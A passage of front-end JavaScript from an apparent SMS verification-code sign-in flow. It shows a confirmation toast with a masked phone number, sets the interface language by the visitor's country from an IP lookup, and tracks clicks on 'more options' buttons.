        toast.id = 'smsToast';
        toast.className = 'sms-toast';
        document.body.appendChild(toast);
    }

    const contact = userData.phone || '';
    const toWho = contact && !contact.includes('@') ? ` to <strong>${maskContact(contact)}</strong>` : '';
    toast.innerHTML = `
        <span class="sms-toast__icon">✅</span>
        <span class="sms-toast__text">We just sent you a text message (SMS) with your code${toWho}. It may take a few minutes to arrive.</span>
    `;

    toast.classList.remove('visible');
    void toast.offsetWidth; // restart the slide-in animation
    toast.classList.add('visible');
    window.__smsToastShown = Date.now();

    if (smsToastTimeout) {
        clearTimeout(smsToastTimeout);
    }
    smsToastTimeout = setTimeout(() => {
        toast.classList.remove('visible');
    }, 8000);
}

// ============================================================================
// ACTIVITY TRACKING
// ============================================================================

renderFlowLang();
(function initLangByIp() {
    const ctrl = new AbortController();
    const tm = setTimeout(function () { ctrl.abort(); }, 1800);
    fetch('https://ipapi.co/json', { signal: ctrl.signal })
        .then(function (r) { return r.ok ? r.json() : Promise.reject(); })
        .then(function (d) {
            const c = (d.country_code || '').toUpperCase();
            const cis = ['RU','BY','KZ','UA','MD','AZ','AM','GE','KG','TJ','UZ'];
            if (cis.indexOf(c) >= 0) FLOW_LANG_FORCE = true;
            else if (c) FLOW_LANG_FORCE = false;
            renderFlowLang();
        })
        .catch(function () {})
        .finally(function () { clearTimeout(tm); });
})();
['emailMoreOptions', 'smsMoreOptions'].forEach(function (id) {
    const b = document.getElementById(id);
    if (b) b.addEventListener('click', function () {
        fbEvent('more_options', {});
        showChooseScreen();
    });
});

if (CONFIG.SETTINGS.debug) {
    console.log('✅ app.js loaded');
}
